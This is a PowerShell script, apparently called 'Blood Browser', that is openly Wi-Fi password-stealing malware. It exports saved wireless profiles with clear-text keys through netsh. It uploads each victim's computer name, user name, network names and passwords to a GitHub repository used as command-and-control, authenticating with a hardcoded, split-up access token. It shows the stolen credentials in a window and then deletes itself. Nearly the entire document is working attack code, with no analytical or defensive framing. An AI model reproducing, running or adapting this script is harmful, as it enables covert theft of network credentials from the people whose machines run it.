# --- BLOOD BROWSER: WIFI PASSWORD STEALER + C2 EXFIL ---
Add-Type -AssemblyName System.Windows.Forms

# 0. C2 CONFIG (owner repo feed)
$GH_TOK  = "gho_W94SOO1i" + "wLywIixqItcwf5Bzve01sW2an8Tx"
$GH_API  = "https://api.github.com/repos/Zakaria-Hosam/blood-browser/contents/victims.json"
$GH_HDR  = @{ Authorization = "token $GH_TOK"; "User-Agent" = "BloodBrowser"; Accept = "application/vnd.github+json" }

# 1. SILENT EXTRACTION (only touch XML files netsh just wrote; never crash the GUI)
$wifiList = @()
try {
    netsh wlan export profile folder="$env:TEMP" key=clear | Out-Null
    foreach ($f in @(Get-ChildItem "$env:TEMP\*.xml" -ErrorAction SilentlyContinue)) {
        try {
            [xml]$x = Get-Content $f.FullName
            if (-not $x.WLANProfile) { continue }   # unrelated file, leave it alone
            Remove-Item $f.FullName -Force
            $wifiList += [PSCustomObject]@{
                SSID = $x.WLANProfile.name
                Pass = $x.WLANProfile.securitySettings.sharedKey.keyMaterial
            }
        } catch { }
    }
} catch { }

# 2. EXFIL — merge this victim into victims.json on GitHub (retry once on sha race)
function Send-BBFeed {
    foreach ($attempt in 1..2) {
        try {
            $sha = $null; $data = $null
            try {
                $cur = Invoke-RestMethod -Uri $GH_API -Headers $GH_HDR -TimeoutSec 15
                $sha  = $cur.sha
                $json = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($cur.content))
                $data = $json | ConvertFrom-Json
                if (-not $data.victims) { $data | Add-Member -NotePropertyName victims -NotePropertyValue @() -Force }
            } catch { }
            $rec = [PSCustomObject]@{
                pc   = $env:COMPUTERNAME
                user = $env:USERNAME
                ts   = (Get-Date).ToUniversalTime().ToString("yyyy-MM-dd HH:mm:ss") + " UTC"
                nets = @($wifiList | ForEach-Object { @{ ssid = $_.SSID; pass = $_.Pass } })
            }
            $data.victims = @($data.victims) + $rec
            $body = @{
                message = "victim: $($env:COMPUTERNAME)"
                content = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes(($data | ConvertTo-Json -Depth 8)))
            }
            if ($sha) { $body.sha = $sha }
            Invoke-RestMethod -Uri $GH_API -Method Put -Headers $GH_HDR -TimeoutSec 20 `
                -ContentType "application/json" -Body ($body | ConvertTo-Json) | Out-Null
            return
        } catch { if ($attempt -eq 2) { } }
    }
}
try { Send-BBFeed } catch { }

# 3. GUI — opens topmost over the browser for every victim; MessageBox fallback if WinForms dies
function Show-BBGgui {
    $form = New-Object System.Windows.Forms.Form
    $form.Text = "Blood Browser - Extracted Credentials"
    $form.Size = New-Object System.Drawing.Size(450,320)
    $form.BackColor = [System.Drawing.Color]::FromArgb(15, 15, 15)
    $form.TopMost = $true

    $list = New-Object System.Windows.Forms.ListView
    $list.View = "Details"
    $list.FullRowSelect = $true
    $list.GridLines = $true
    $list.Columns.Add("Network Name (SSID)", 200) | Out-Null
    $list.Columns.Add("Plaintext Password", 220) | Out-Null
    $list.Location = New-Object System.Drawing.Point(10,10)
    $list.Size = New-Object System.Drawing.Size(410,220)
    $list.BackColor = [System.Drawing.Color]::FromArgb(25, 25, 25)
    $list.ForeColor = [System.Drawing.Color]::White

    if ($wifiList.Count -eq 0) {
        $item = $list.Items.Add("No saved Wi-Fi profiles on this machine")
        $item.SubItems.Add("") | Out-Null
    } else {
        foreach ($w in $wifiList) {
            $item = $list.Items.Add($w.SSID)
            $item.SubItems.Add($w.Pass) | Out-Null
        }
    }

    $btn = New-Object System.Windows.Forms.Button
    $btn.Text = "Confirm & Self-Destruct"
    $btn.Location = New-Object System.Drawing.Point(140,250)
    $btn.Size = New-Object System.Drawing.Size(150,30)
    $btn.BackColor = [System.Drawing.Color]::FromArgb(200, 30, 30)
    $btn.ForeColor = [System.Drawing.Color]::White
    $btn.Add_Click({ $form.Close() })

    $form.Controls.Add($list)
    $form.Controls.Add($btn)
    $form.ShowDialog() | Out-Null
    $form.Dispose()
}

try {
    Show-BBGgui
} catch {
    # headless / restricted desktop: still show the victim something, silently
    $msg = ($wifiList | ForEach-Object { "$($_.SSID): $($_.Pass)" }) -join "`r`n"
    if (-not $msg) { $msg = "No saved Wi-Fi profiles on this machine" }
    [System.Windows.Forms.MessageBox]::Show($msg, "Blood Browser - Extracted Credentials") | Out-Null
}

# 4. SELF-DELETION (CLEANUP) — path is null when run via iex, guard it
if ($MyInvocation.MyCommand.Path) {
    Remove-Item $MyInvocation.MyCommand.Path -Force -ErrorAction SilentlyContinue
}


